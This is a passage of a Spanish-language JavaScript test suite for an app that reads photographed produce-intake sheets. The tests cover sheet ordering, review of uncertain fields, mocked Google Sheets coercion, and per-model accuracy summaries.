  // Verificar fondo blanco (255,255,255), rótulo rojo #C00000 (192,0,0) negrita 22px y drawImage exacto sin multiplicar por K
  assert.ok(dom.fillRectCalls[0].fillStyle === 'rgb(255, 255, 255)' || dom.fillRectCalls[0].fillStyle === '#FFFFFF');
  const primeraCelda = paginas[0].celdas[0];
  const primerDraw = dom.drawCalls[0];
  assert.deepStrictEqual(primerDraw.args.slice(1), [
    primeraCelda.origen.x, primeraCelda.origen.y, primeraCelda.origen.w, primeraCelda.origen.h,
    primeraCelda.destino.x, primeraCelda.destino.y, primeraCelda.destino.w, primeraCelda.destino.h
  ], 'drawImage debe usar origen y destino tal cual los da componerLaminas, sin multiplicar por K');

  const primerTexto = dom.fillTextCalls[0];
  assert.ok(primerTexto.fillStyle === 'rgb(192, 0, 0)' || primerTexto.fillStyle === '#C00000');
  assert.strictEqual(primerTexto.font, 'bold 22px sans-serif');
  assert.strictEqual(primerTexto.t, primeraCelda.id);
  assert.strictEqual(dom.toDataUrlCalls[0].mime, 'image/jpeg');
  assert.strictEqual(dom.toDataUrlCalls[0].calidad, 0.85);

  // Hoja entera escalada a 2400px de lado mayor y JPEG 0.85
  dom.toDataUrlCalls.length = 0;
  dom.SLLeerHoja.exportarHojaJpeg(canvasHoja, 2400);
  const lastExport = dom.toDataUrlCalls[dom.toDataUrlCalls.length - 1];
  assert.strictEqual(Math.max(lastExport.width, lastExport.height), 2400);
  assert.strictEqual(lastExport.mime, 'image/jpeg');
  assert.strictEqual(lastExport.calidad, 0.85);
});

// ============================================================================
// 12. Varias fotos (G.2): 3 fotos con la 2ª ilegible, 6 mezcladas en orden exacto
//     con sin-fecha al final y tipo por QR (nunca nombre), y foto repetida leída 1 vez
// ============================================================================
runTest('12. Varias fotos: fallo aislado no para las demás, orden exacto G.2 por QR y foto duplicada leída 1 vez', async () => {
  // 12a) Orden exacto en núcleo (y pantalla) con 6 mezcladas de 2 días + 3 tipos + 1 sin fecha
  const mezcladas = [
    { codigo: 'CARGA-H-v8', nombre_archivo: 'ENTRADA_falsa.jpg', fecha: '2026-12-20', numero_hoja: '1', id: 'c20' },
    { codigo: 'HTORO-v9', nombre_archivo: 'CARGA_falsa.jpg', fecha: '', numero_hoja: '1', id: 'sinfecha' },
    { codigo: 'CAMBIOS-v4', nombre_archivo: '01_primera.jpg', fecha: '2026-12-19', numero_hoja: '1', id: 'cam19' },
    { codigo: 'HTORO-v9', nombre_archivo: '99_ultima.jpg', fecha: '2026-12-19', numero_hoja: '2', id: 'ent19_2' },
    { codigo: 'CARGA-H-v8', nombre_archivo: '00_antes.jpg', fecha: '2026-12-19', numero_hoja: '1', id: 'c19' },
    { codigo: 'HTORO-v9', nombre_archivo: 'medio.jpg', fecha: '2026-12-20', numero_hoja: '1', id: 'ent20' },
    { codigo: 'HTORO-v9', nombre_archivo: 'otro.jpg', fecha: '2026-12-19', numero_hoja: '1', id: 'ent19_1' }
  ];
  const ordenadas = nucleo.ordenarHojasParaRevisar_(mezcladas);
  assert.deepStrictEqual(
    ordenadas.map(x => x.id),
    ['ent19_1', 'ent19_2', 'cam19', 'c19', 'ent20', 'c20', 'sinfecha'],
    'Debe ordenar: fecha asc -> ENTRADA < CAMBIOS < CARGA (por QR) -> nº hoja; sin fecha al final'
  );

  // 12b) Flujo completo en pantalla leer-hoja.html: 3 fotos con la 2ª ilegible + foto duplicada
  const llamadasApiLeer = [];
  const mapaFotos = {
    'foto1.jpg': { codigo: 'CARGA-H-v8', fecha: '2026-12-20', hoja: '1' },
    'foto2_rota.jpg': { rota: true },
    'foto3.jpg': { codigo: 'HTORO-v9', fecha: '2026-12-19', hoja: '1' }
  };

  let archivoActual = '';
  const dom = crearDomLeerHoja({
    createImageBitmap: (file) => {
      archivoActual = file.name;
      if (mapaFotos[file.name] && mapaFotos[file.name].rota) {
        return Promise.reject(new Error('Foto borrosa sin QR'));
      }
      return Promise.resolve({ width: 100, height: 100, close: () => {} });
    },
    getImageData: () => ({ width: 100, height: 100, data: new Uint8ClampedArray(100 * 100 * 4), _archivo: archivoActual }),
    SLBridge: {
      call(fnName, payload) {
        if (fnName === 'apiLeerHoja') {
          llamadasApiLeer.push(payload.codigo);
          const info = Object.values(mapaFotos).find(x => x.codigo === payload.codigo);
          return Promise.resolve({
            ok: true,
            id_lectura: 'LEC-' + llamadasApiLeer.length,
            codigo: payload.codigo,
            campos: {},
            filas_tachadas: [],
            cabecera: { fecha: info.fecha, agricultor: '42', numero_hoja: info.hoja, sigue: 'NO' },
            avisos: [],
            agricultores: {},
            sin_ia: false
          });
        }
        return Promise.resolve([]);
      }
    }
  });

  // Inyectar lector ligero en el sandbox de pantalla
  dom.sandbox.window.jsQR = () => null;
  dom.sandbox.window.PLANTILLAS_HOJAS = { 'HTORO-v9': { cols: ['PROD', 'CAJAS'], filas: [] }, 'CARGA-H-v8': { cols: ['PROD', 'CAJAS'], filas: [] } };
  dom.sandbox.window.LectorHojas = {
    VERSION: 3,
    K: 3,
    leer(imData) {
      const info = mapaFotos[imData._archivo];
      if (!info || info.rota) return { ok: false, error: 'No se ve el QR' };
      return { ok: true, codigo: info.codigo, filas: [], recortes: [], avisos: [], hoja: { width: 100, height: 100, data: new Uint8ClampedArray(16) } };
    },
    componerLaminas: () => [{ ancho: 1500, alto: 400, celdas: [] }]
  };

  // Enviar 4 entradas donde foto1.jpg viene repetida dos veces y foto2_rota.jpg falla
  const f1 = { name: 'foto1.jpg', type: 'image/jpeg', size: 12345, lastModified: 1000 };
  const f1Dup = { name: 'foto1.jpg', type: 'image/jpeg', size: 12345, lastModified: 1000 };
  const f2Rota = { name: 'foto2_rota.jpg', type: 'image/jpeg', size: 555, lastModified: 1001 };
  const f3 = { name: 'foto3.jpg', type: 'image/jpeg', size: 67890, lastModified: 1002 };

  const resLote = await dom.SLLeerHoja.leerArchivos([f1, f2Rota, f3, f1Dup]);
  assert.strictEqual(resLote.ok, true);
  assert.strictEqual(llamadasApiLeer.length, 2, 'La foto duplicada solo se lee una vez y la rota no llama a apiLeerHoja');
  assert.strictEqual(resLote.errores.length, 1, 'La foto rota queda registrada en errores');
  assert.strictEqual(resLote.leidas.length, 2, 'Las otras 2 se leen correctamente');
  // Orden de revisión: HTORO-v9 del 19/12 antes que CARGA-H-v8 del 20/12
  assert.strictEqual(resLote.leidas[0].codigo, 'HTORO-v9');
  assert.strictEqual(resLote.leidas[1].codigo, 'CARGA-H-v8');
  assert.strictEqual(dom.SLLeerHoja.hojasPendientesSinGuardar(), 2);

  // Intentar volver con hojas sin guardar muestra aviso «Quedan 2 hojas sin guardar.»
  dom.document.getElementById('btnLeerHojaVolver').click();
  assert.strictEqual(dom.document.getElementById('lhAvisoSinGuardar').classList.contains('sl-hidden'), false);
  assert.strictEqual(dom.document.getElementById('lhAvisoSinGuardarTxt').textContent, 'Quedan 2 hojas sin guardar.');
});

// ============================================================================
// 13. apiResumenLecturas: cuenta bien un error sin aviso fabricado y desglose por modelo
// ============================================================================
runTest('13. apiResumenLecturas cuenta bien errores sin aviso (seguro != confirmado), % bien y desglose por modelo', () => {
  const camposOk = camposOkEntrada();
  const { env, svc } = crearServicioPrueba({
    urlFetchApp: { fetchAll: () => [crearRespAnthropic(camposOk, { input_tokens: 1000, output_tokens: 200 }), crearRespAnthropic(camposOk, { input_tokens: 1000, output_tokens: 200 })] },
    agricultores: [{ numero: '42', nombre: 'Ag 42', activo: true }]
  });

  // Hoja 1 con Sonnet: f1c1 fue propuesto seguro '45', pero el humano confirma '48' -> 1 ERROR SIN AVISO!
  const lec1 = conContextoDePrueba_('Encargado13', 'ENCARGADO', () => svc.leerHoja(crearDatosEntradaBasicos()));
  assert.strictEqual(lec1.campos.f1c1.d, false);
  assert.strictEqual(lec1.campos.f1c1.p, '45');

  const conf1 = conContextoDePrueba_('Encargado13', 'ENCARGADO', () => svc.confirmarHoja(lec1.id_lectura, {
    codigo: 'HTORO-v9',
    fecha: '2026-12-20',
    agricultor: '42',
    numero_hoja: '1',
    sigue: 'NO',
    campos: { f1c1: '48', f1c3: '540', sigue: 'NO' }, // f1c1 cambia de 45 (seguro!) a 48 -> error sin aviso
    lineas: [{ fila: 1, producto: 'Tomate Ficticio', columna: 'CAJAS MADERA', cajas: 48, kilos: 540, pale: 'EURO' }]
  }));
  assert.strictEqual(conf1.ok, true);

  const resumen = conContextoDePrueba_('Encargado13', 'ENCARGADO', () => svc.resumenLecturas({ dias: 7 }));
  assert.strictEqual(resumen.hojas, 1);
  assert.strictEqual(resumen.campos, 3);
  assert.strictEqual(resumen.errores_sin_aviso, 1, 'Debe contar exactamente 1 error sin aviso fabricado');
  assert.strictEqual(resumen.pct_bien, 66.7);
  assert.ok(resumen.coste_medio_usd > 0);
  assert.ok(resumen.por_modelo['claude-sonnet-5-5'], 'Debe desglosar por modelo');
  assert.strictEqual(resumen.por_modelo['claude-sonnet-5-5'].hojas, 1);
  assert.strictEqual(resumen.por_modelo['claude-sonnet-5-5'].errores_sin_aviso, 1);
  assert.strictEqual(env.repo.getHojasLecturas().length, 1);
});

// ============================================================================
// RONDA DE CORRECCIÓN 1 (PUNTOS 1 A 12 + PRUEBA AL AZAR DE 200 HOJAS)
// ============================================================================

/**
 * Envuelve las hojas del Spreadsheet mock para imitar la coerción real de Google Sheets:
 * sin formato '@' ANTES de setValues, 'YYYY-MM-DD' y 'D/M' se convierten en Date y
 * los dígitos puros ('42', '1') se convierten en Number.
 */
function envolverSpreadsheetComoSheetsReal(ss) {
  function envolverHoja(sh) {
    if (!sh || sh._sheetsCoercionWrapped) return sh;
    sh._sheetsCoercionWrapped = true;
    const formatos = new Map();
    const origGetRange = sh.getRange.bind(sh);
    sh.getRange = function (r, c, nr, nc) {
      const rng = origGetRange(r, c, nr, nc);
      const origSetFmt = rng.setNumberFormat ? rng.setNumberFormat.bind(rng) : null;
      rng.setNumberFormat = function (fmt) {
        for (let i = 0; i < (nr || 1); i++) {
          for (let j = 0; j < (nc || 1); j++) {
            formatos.set(`${r + i}:${c + j}`, fmt);
          }
        }
        return origSetFmt ? origSetFmt(fmt) : rng;
      };
      const origSetVals = rng.setValues.bind(rng);
      rng.setValues = function (vals) {
        const coerced = vals.map((row, ri) => row.map((v, ci) => {
          const fmt = formatos.get(`${r + ri}:${c + ci}`) || 'General';
          if (fmt === '@' || typeof v !== 'string') return v;
          if (/^\d{4}-\d{2}-\d{2}$/.test(v)) {
            const [y, m, d] = v.split('-').map(Number);
            return new Date(Date.UTC(y, m - 1, d, 0, 0, 0));
          }
          if (/^\d{1,2}\/\d{1,2}$/.test(v)) {
            const [d, m] = v.split('/').map(Number);
            return new Date(Date.UTC(2026, m - 1, d, 0, 0, 0));
          }
          if (/^\d+$/.test(v)) return Number(v);
          return v;
        }));
        return origSetVals(coerced);
      };
      return rng;
    };
    return sh;
  }
  const origGet = ss.getSheetByName.bind(ss);
  ss.getSheetByName = (n) => envolverHoja(origGet(n));
  const origIns = ss.insertSheet.bind(ss);
  ss.insertSheet = (n) => envolverHoja(origIns(n));
  return ss;
}

// 14. Ronda 1 P1: Corregir CAJAS HECHAS o DESTRÍO CAJAS en CAMBIOS no pisa CAJAS USADAS
runTest('14. Ronda 1 (P1): en CAMBIOS corregir CAJAS HECHAS o DESTRÍO desde duda o fila no pisa CAJAS USADAS', async () => {
  let enviado = null;
  const dom = crearDomLeerHoja({
    SLBridge: {
      call(fn, id, payload) {
        if (fn === 'apiConfirmarHoja') { enviado = payload; return Promise.resolve({ ok: true, id_hoja: 'H1' }); }
        return Promise.resolve([]);
      }
    }
  });
  const hoja = {
    id_lectura: 'LEC-R1-P1', codigo: 'CAMBIOS-v5',
    cabecera: { fecha: '2026-12-20', agricultor: '', numero_hoja: '1', sigue: 'NO' },
    campos: {
      f1c2: { a: '20', b: '20', p: '20', d: false },
      f1c3: { a: '18', b: '19', p: '18', d: true },
      f1c4: { a: '2', b: '1', p: '2', d: true },
      f1c5: { a: '42', b: '42', p: '42', d: false },
      f1c6: { a: '16/12', b: '16/12', p: '16/12', d: false }
    },
    camposMeta: [
      { id: 'f1c2', tipo: 'cajas', fila: 1, columna: 'CAJAS USADAS' },
      { id: 'f1c3', tipo: 'cajas', fila: 1, columna: 'CAJAS HECHAS' },
      { id: 'f1c4', tipo: 'cajas', fila: 1, columna: 'DESTRÍO CAJAS' },
      { id: 'f1c5', tipo: 'agricultor', fila: 1, columna: '¿DE QUIÉN ERA? Nº DE LA CHULETA' },
      { id: 'f1c6', tipo: 'fecha', fila: 1, columna: '¿QUÉ DÍA ENTRÓ? DÍA / MES' }
    ],
    valores: { f1c2: '20', f1c3: '18', f1c4: '2', f1c5: '42', f1c6: '16/12' },
    tocados: {},
    filasLector: [{ fila: 1, producto: 'Moresco G', x: [], pale: '' }],
    filas_tachadas: [], avisos: [], agricultores: { '42': 'Finca Demo 42' }
  };
  dom.SLLeerHoja.renderHojaEnRevision(hoja);

  const inpDudaHechas = dom.document.getElementById('lhRevDudas').findAll(n => n.getAttribute && n.getAttribute('data-duda-id') === 'f1c3')[0];
  const inpDudaDestrio = dom.document.getElementById('lhRevDudas').findAll(n => n.getAttribute && n.getAttribute('data-duda-id') === 'f1c4')[0];
  inpDudaHechas.value = '19';
  inpDudaHechas.dispatchEvent('input');
  inpDudaDestrio.value = '1';
  inpDudaDestrio.dispatchEvent('input');

  // El input de la fila de hechas/destrío se actualizó y el de usadas sigue en '20'
  const inpFilaUsadas = dom.document.getElementById('lhResFilas').findAll(n => n.getAttribute && n.getAttribute('data-campo-id') === 'f1c2')[0];
  const inpFilaHechas = dom.document.getElementById('lhResFilas').findAll(n => n.getAttribute && n.getAttribute('data-campo-id') === 'f1c3')[0];
  assert.strictEqual(inpFilaUsadas.value, '20');
  assert.strictEqual(inpFilaHechas.value, '19');

  await dom.SLLeerHoja.confirmarHojaActual(true);
  assert.strictEqual(enviado.lineas[0].cajas, '20');
  assert.strictEqual(enviado.lineas[0].cajas_hechas, '19');
  assert.strictEqual(enviado.lineas[0].destrio, '1');
  assert.strictEqual(enviado.lineas[0].agricultor, '42');
  assert.strictEqual(enviado.lineas[0].fecha_entrada, '16/12');
});

// 15. Ronda 1 P2: Dudas de cabecera (fecha, agricultor, hoja nº, sigue) sincronizan en ambos sentidos y se guardan
runTest('15. Ronda 1 (P2): corregir cab0..cabN y sigue recompone cabecera y se guarda; editar cabecera actualiza cifras', async () => {
  let enviado = null;
  const dom = crearDomLeerHoja({
    SLBridge: {
      call(fn, id, payload) {
        if (fn === 'apiConfirmarHoja') { enviado = payload; return Promise.resolve({ ok: true, id_hoja: 'H2' }); }
        return Promise.resolve([]);
      }
    }
  });
  const hoja = {
    id_lectura: 'LEC-R1-P2', codigo: 'HTORO-v9',
    cabecera: { fecha: '2026-12-20', agricultor: '245', numero_hoja: '1', sigue: 'NO' },
    campos: {
      cab0: { a: '2', b: '2', p: '2', d: false },
      cab1: { a: '0', b: '1', p: '0', d: true },
      cab2: { a: '1', b: '1', p: '1', d: false },
      cab3: { a: '2', b: '2', p: '2', d: false },
      cab4: { a: '2', b: '2', p: '2', d: false },
      cab5: { a: '6', b: '6', p: '6', d: false },
      cab6: { a: '2', b: '2', p: '2', d: false },
      cab7: { a: '4', b: '4', p: '4', d: false },
      cab8: { a: '5', b: '2', p: '5', d: true },
      cab9: { a: '1', b: '2', p: '1', d: true },
      sigue: { a: 'NO', b: 'SI', p: 'NO', d: true },
      f1c1: { a: '30', b: '30', p: '30', d: false }
    },
    camposMeta: [
      { id: 'cab0', tipo: 'digito', campo: 'fecha', posicion: 0 },
      { id: 'cab1', tipo: 'digito', campo: 'fecha', posicion: 1 },
      { id: 'cab2', tipo: 'digito', campo: 'fecha', posicion: 2 },
      { id: 'cab3', tipo: 'digito', campo: 'fecha', posicion: 3 },
      { id: 'cab4', tipo: 'digito', campo: 'fecha', posicion: 4 },
      { id: 'cab5', tipo: 'digito', campo: 'fecha', posicion: 5 },
      { id: 'cab6', tipo: 'digito', campo: 'agricultor', posicion: 0 },
      { id: 'cab7', tipo: 'digito', campo: 'agricultor', posicion: 1 },
      { id: 'cab8', tipo: 'digito', campo: 'agricultor', posicion: 2 },
      { id: 'cab9', tipo: 'digito', campo: 'hoja', posicion: 0 },
      { id: 'sigue', tipo: 'rodeado' },
      { id: 'f1c1', tipo: 'cajas', fila: 1, columna: 'CAJAS MADERA TDA' }
    ],
    valores: { cab0: '2', cab1: '0', cab2: '1', cab3: '2', cab4: '2', cab5: '6', cab6: '2', cab7: '4', cab8: '5', cab9: '1', sigue: 'NO', f1c1: '30' },
    tocados: {},
    filasLector: [{ fila: 1, producto: 'Rojo GGG', x: [], pale: 'EURO' }],
    filas_tachadas: [], avisos: [], agricultores: { '242': 'Finca Demo 242', '108': 'Finca Demo 108' }
  };
  dom.SLLeerHoja.renderHojaEnRevision(hoja);

  // Corregir dudas en «Para revisar»: día 20->21, agricultor 245->242, hoja 1->2, sigue NO->SI
  const getDuda = (id) => dom.document.getElementById('lhRevDudas').findAll(n => n.getAttribute && n.getAttribute('data-duda-id') === id)[0];
  const getCab = (c) => dom.document.getElementById('lhRevCabecera').findAll(n => n.getAttribute && n.getAttribute('data-cab-campo') === c)[0];

  getDuda('cab1').value = '1'; getDuda('cab1').dispatchEvent('input');
  getDuda('cab8').value = '2'; getDuda('cab8').dispatchEvent('input');
  getDuda('cab9').value = '2'; getDuda('cab9').dispatchEvent('input');
  getDuda('sigue').value = 'SI'; getDuda('sigue').dispatchEvent('input');

  assert.strictEqual(getCab('fecha').value, '2026-12-21');
  assert.strictEqual(getCab('agricultor').value, '242');
  assert.strictEqual(getCab('hoja').value, '2');
  assert.strictEqual(getCab('sigue').value, 'SI');

  await dom.SLLeerHoja.confirmarHojaActual(true);
  assert.strictEqual(enviado.fecha, '2026-12-21');
  assert.strictEqual(enviado.agricultor, '242');
  assert.strictEqual(enviado.numero_hoja, '2');
  assert.strictEqual(enviado.sigue, 'SI');

  // Y al revés: editar en Cabecera actualiza hoja.valores y las cifras en «Para revisar»
  getCab('agricultor').value = '108';
  getCab('agricultor').dispatchEvent('input');
  assert.strictEqual(hoja.valores.cab6, '1');
  assert.strictEqual(hoja.valores.cab7, '0');
  assert.strictEqual(hoja.valores.cab8, '8');
  assert.strictEqual(getDuda('cab8').value, '8');

  getCab('fecha').value = '2026-12-24';
  getCab('fecha').dispatchEvent('input');
  assert.strictEqual(hoja.valores.cab0, '2');
  assert.strictEqual(hoja.valores.cab1, '4');
  assert.strictEqual(getDuda('cab1').value, '4');
});

// 16. Ronda 1 P3 y P4: Cajas en dos columnas de la misma fila se ven, suman, envían y guardan ambas + aviso real
runTest('16. Ronda 1 (P3 y P4): cajas en dos columnas (60 y 40) se ven, suman 100, envían 2 líneas (kilos/palé una vez) y salta aviso', async () => {
  const { env, svc } = crearServicioPrueba({
    propsInicial: { AGENTE_ACTIVO: 'NO' },
    agricultores: [{ numero: '42', nombre: 'Finca Demo 42', activo: true }]
  });
  const lec = conContextoDePrueba_('EncP3', 'ENCARGADO', () => svc.leerHoja(crearDatosEntradaBasicos({
    campos: [
      { id: 'f1c1', tipo: 'cajas', fila: 1, columna: 'CAJAS MADERA TDA' },
      { id: 'f1c2', tipo: 'cajas', fila: 1, columna: 'CAJAS MADERA BLANCA' },
      { id: 'f1c3', tipo: 'kilos', fila: 1, columna: 'KG BRUTOS' }
    ],
    filas: [{ fila: 1, producto: 'Rojo GG', pale: 'EURO', x: [] }]
  })));

  let primerResp = null;
  let enviado = null;
  const dom = crearDomLeerHoja({
    SLBridge: {
      call(fn, id, payload, opts) {
        if (fn === 'apiConfirmarHoja') {
          enviado = payload;
          const r = conContextoDePrueba_('EncP3', 'ENCARGADO', () => svc.confirmarHoja(id, payload, opts));
          if (!primerResp) primerResp = r;
          return Promise.resolve(r);
        }
        return Promise.resolve([]);
      }
    }
  });

  const hoja = {
    id_lectura: lec.id_lectura, codigo: 'HTORO-v9',
    cabecera: { fecha: '2026-12-20', agricultor: '42', numero_hoja: '1', sigue: 'NO' },
    campos: {
      f1c1: { a: '60', b: '60', p: '60', d: false },
      f1c2: { a: '40', b: '40', p: '40', d: false },
      f1c3: { a: '950', b: '950', p: '950', d: false }
    },
    camposMeta: [
      { id: 'f1c1', tipo: 'cajas', fila: 1, columna: 'CAJAS MADERA TDA' },
      { id: 'f1c2', tipo: 'cajas', fila: 1, columna: 'CAJAS MADERA BLANCA' },
      { id: 'f1c3', tipo: 'kilos', fila: 1, columna: 'KG BRUTOS' }
    ],
    valores: { f1c1: '60', f1c2: '40', f1c3: '950' },
    tocados: {},
    filasLector: [{ fila: 1, producto: 'Rojo GG', pale: 'EURO', x: [] }],
    filas_tachadas: [], avisos: [], agricultores: { '42': 'Finca Demo 42' }
  };
  dom.SLLeerHoja.renderHojaEnRevision(hoja);

  // Ambas columnas visibles en la fila y sumadas en lhRevSumas (60 + 40 = 100)
  const inputsFila = dom.document.getElementById('lhResFilas').findAll(n => n.getAttribute && n.getAttribute('data-campo-id'));
  assert.strictEqual(inputsFila.map(i => i.getAttribute('data-campo-id')).includes('f1c1'), true);
  assert.strictEqual(inputsFila.map(i => i.getAttribute('data-campo-id')).includes('f1c2'), true);
  assert.ok(dom.document.getElementById('lhRevSumas').textContent.includes('Total: 100 cajas'));

  // Primer intento sin aceptar avisos -> HOJA_CON_AVISOS con «hay cajas en dos columnas» y SIN falso «falta el palé» ni «faltan los kilos»
  await dom.SLLeerHoja.confirmarHojaActual(false);
  assert.strictEqual(enviado.lineas.length, 2);
  assert.strictEqual(enviado.lineas[0].cajas, '60');
  assert.strictEqual(enviado.lineas[0].kilos, '950');
  assert.strictEqual(enviado.lineas[0].pale, 'EURO');
  assert.strictEqual(enviado.lineas[1].cajas, '40');
  assert.strictEqual(enviado.lineas[1].kilos, '');
  assert.strictEqual(enviado.lineas[1].pale, '');
  assert.strictEqual(primerResp.success, false);
  assert.strictEqual(primerResp.errorCode, 'HOJA_CON_AVISOS');
  assert.deepStrictEqual(primerResp.avisos, ['Fila 1 (Rojo GG): hay cajas en dos columnas.']);

  // Guardar de todos modos -> se guardan ambas líneas en HOJAS_LINEAS con kilos y palé en una sola
  await dom.SLLeerHoja.confirmarHojaActual(true);
  const lineasGuardadas = env.repo.getHojasLineas();
  assert.strictEqual(lineasGuardadas.length, 2);
  assert.strictEqual(lineasGuardadas[0].cajas + lineasGuardadas[1].cajas, 100);
  assert.strictEqual(lineasGuardadas[0].kilos + lineasGuardadas[1].kilos, 950);
  assert.strictEqual(lineasGuardadas[0].pale, 'EURO');
  assert.strictEqual(lineasGuardadas[1].pale, '');
});

// 17. Ronda 1 P5: Tocar una casilla de cajas en CAMBIOS NO da por vistas las demás dudas de la fila
runTest('17. Ronda 1 (P5): tocar CAJAS USADAS en CAMBIOS no da por vistas CAJAS HECHAS ni DESTRÍO', () => {
  const dom = crearDomLeerHoja();
  const hoja = {
    id_lectura: 'LEC-R1-P5', codigo: 'CAMBIOS-v5',
    cabecera: { fecha: '2026-12-20', agricultor: '', numero_hoja: '1', sigue: 'NO' },
    campos: {
      f1c2: { a: '20', b: '21', p: '20', d: true },
      f1c3: { a: '18', b: '19', p: '18', d: true },
      f1c4: { a: '2', b: '1', p: '2', d: true }
    },
    camposMeta: [
      { id: 'f1c2', tipo: 'cajas', fila: 1, columna: 'CAJAS USADAS' },
      { id: 'f1c3', tipo: 'cajas', fila: 1, columna: 'CAJAS HECHAS' },
      { id: 'f1c4', tipo: 'cajas', fila: 1, columna: 'DESTRÍO CAJAS' }
    ],
    valores: { f1c2: '20', f1c3: '18', f1c4: '2' },
    tocados: {},
    filasLector: [{ fila: 1, producto: 'Moresco G', x: [], pale: '' }],
    filas_tachadas: [], avisos: [], agricultores: {}
  };
  dom.SLLeerHoja.renderHojaEnRevision(hoja);

  const btn = dom.document.getElementById('btnLhGuardarHoja');
  assert.strictEqual(btn.disabled, true);
  assert.strictEqual(btn.textContent, 'Revisa 3 dudas para guardar');

  const getFilaInp = (id) => dom.document.getElementById('lhResFilas').findAll(n => n.getAttribute && n.getAttribute('data-campo-id') === id)[0];
  getFilaInp('f1c2').value = '21';
  getFilaInp('f1c2').dispatchEvent('input');

  assert.strictEqual(hoja.tocados.f1c2, true);
  assert.strictEqual(hoja.tocados.f1c3, undefined, 'No debe marcar f1c3 al tocar f1c2');
  assert.strictEqual(hoja.tocados.f1c4, undefined, 'No debe marcar f1c4 al tocar f1c2');
  assert.strictEqual(btn.disabled, true);
  assert.strictEqual(btn.textContent, 'Revisa 2 dudas para guardar');

  getFilaInp('f1c3').value = '19'; getFilaInp('f1c3').dispatchEvent('input');
  assert.strictEqual(btn.disabled, true);
  assert.strictEqual(btn.textContent, 'Revisa 1 duda para guardar');

  getFilaInp('f1c4').value = '1'; getFilaInp('f1c4').dispatchEvent('input');
  assert.strictEqual(btn.disabled, false);
  assert.strictEqual(btn.textContent, 'Guardar hoja');
});

// 18. Ronda 1 P6: Casilla con tinta y lectura vacía "" + seguro=true
runTest('18. Ronda 1 (P6): vacío con seguro=true es dudoso en f<n>c<n>, fecha y agricultor; seguro solo en hoja nº y sigue', () => {
  const metas = [
    { id: 'f1c1', tipo: 'cajas', fila: 1, columna: 'CAJAS' },
    { id: 'cab0', tipo: 'digito', campo: 'fecha', posicion: 0 },
    { id: 'cab6', tipo: 'digito', campo: 'agricultor', posicion: 0 },
    { id: 'cab9', tipo: 'digito', campo: 'hoja', posicion: 0 },
    { id: 'sigue', tipo: 'rodeado' }
  ];
  const respVacia = {
    ok: true,
    mapa: Object.fromEntries(metas.map(m => [m.id, { id: m.id, valor: '', seguro: true, tachado: false }]))
  };
  const fusion = nucleo.juntarLecturasHoja_(metas, respVacia, respVacia);
  assert.strictEqual(fusion.campos.f1c1.d, true, 'f<n>c<n> vacío debe ser siempre dudoso');
  assert.strictEqual(fusion.campos.cab0.d, true, 'fecha vacía debe ser dudosa');
  assert.strictEqual(fusion.campos.cab6.d, true, 'agricultor vacío debe ser dudoso');
  assert.strictEqual(fusion.campos.cab9.d, false, 'hoja nº vacía puede ser segura');
  assert.strictEqual(fusion.campos.sigue.d, false, 'sigue vacío puede ser seguro');
});

// 19. Ronda 1 P7: Corregir fila segura (60->66) y marcar «No contar» cuentan exactamente los errores sin aviso
runTest('19. Ronda 1 (P7): corregir fila segura 60->66 cuenta 1 error sin aviso; «No contar» solo cuenta si se propuso toda segura', async () => {
  const cabMetas = [
    { id: 'cab0', tipo: 'digito', campo: 'fecha', posicion: 0 },
    { id: 'cab1', tipo: 'digito', campo: 'fecha', posicion: 1 },
    { id: 'cab2', tipo: 'digito', campo: 'fecha', posicion: 2 },
    { id: 'cab3', tipo: 'digito', campo: 'fecha', posicion: 3 },
    { id: 'cab4', tipo: 'digito', campo: 'fecha', posicion: 4 },
    { id: 'cab5', tipo: 'digito', campo: 'fecha', posicion: 5 },
    { id: 'cab6', tipo: 'digito', campo: 'agricultor', posicion: 0 },
    { id: 'cab7', tipo: 'digito', campo: 'agricultor', posicion: 1 },
    { id: 'cab8', tipo: 'digito', campo: 'agricultor', posicion: 2 },
    { id: 'cab9', tipo: 'digito', campo: 'hoja', posicion: 0 }
  ];
  const cabIa = [
    { id: 'cab0', valor: '2', seguro: true, tachado: false },
    { id: 'cab1', valor: '0', seguro: true, tachado: false },
    { id: 'cab2', valor: '1', seguro: true, tachado: false },
    { id: 'cab3', valor: '2', seguro: true, tachado: false },
    { id: 'cab4', valor: '2', seguro: true, tachado: false },
    { id: 'cab5', valor: '6', seguro: true, tachado: false },
    { id: 'cab6', valor: '0', seguro: true, tachado: false },
    { id: 'cab7', valor: '4', seguro: true, tachado: false },
    { id: 'cab8', valor: '2', seguro: true, tachado: false },
    { id: 'cab9', valor: '1', seguro: true, tachado: false }
  ];
  const camposIa = cabIa.concat([
    { id: 'f1c1', valor: '60', seguro: true, tachado: false },
    { id: 'f1c3', valor: '600', seguro: true, tachado: false },
    { id: 'f2c1', valor: '15', seguro: true, tachado: false },
    { id: 'f2c3', valor: '150', seguro: true, tachado: false },
    { id: 'f3c1', valor: '10', seguro: false, tachado: false },
    { id: 'f3c3', valor: '100', seguro: true, tachado: false }
  ]);
  const { svc } = crearServicioPrueba({
    urlFetchApp: { fetchAll: () => [crearRespAnthropic(camposIa), crearRespAnthropic(camposIa)] },
    agricultores: [{ numero: '42', nombre: 'Finca Demo 42', activo: true }]
  });
  const metas = cabMetas.concat([
    { id: 'f1c1', tipo: 'cajas', fila: 1, columna: 'CAJAS MADERA TDA' },
    { id: 'f1c3', tipo: 'kilos', fila: 1, columna: 'KG BRUTOS' },
    { id: 'f2c1', tipo: 'cajas', fila: 2, columna: 'CAJAS MADERA TDA' },
    { id: 'f2c3', tipo: 'kilos', fila: 2, columna: 'KG BRUTOS' },
    { id: 'f3c1', tipo: 'cajas', fila: 3, columna: 'CAJAS MADERA TDA' },
    { id: 'f3c3', tipo: 'kilos', fila: 3, columna: 'KG BRUTOS' }
  ]);
  const lec = conContextoDePrueba_('EncP7', 'ENCARGADO', () => svc.leerHoja(crearDatosEntradaBasicos({
    campos: metas,
    filas: [
      { fila: 1, producto: 'Rojo GGG', pale: 'EURO', x: [] },
      { fila: 2, producto: 'Rojo GG', pale: 'EURO', x: [] },
      { fila: 3, producto: 'Rojo G', pale: 'EURO', x: [] }
    ]
  })));

  const dom = crearDomLeerHoja({
    SLBridge: {
      call(fn, id, payload, opts) {
        if (fn === 'apiConfirmarHoja') {
          return Promise.resolve(conContextoDePrueba_('EncP7', 'ENCARGADO', () => svc.confirmarHoja(id, payload, opts)));
        }
        return Promise.resolve([]);
      }
    }
  });
  const valoresInit = {};
  Object.keys(lec.campos).forEach(k => { valoresInit[k] = lec.campos[k].p; });
  const hoja = {
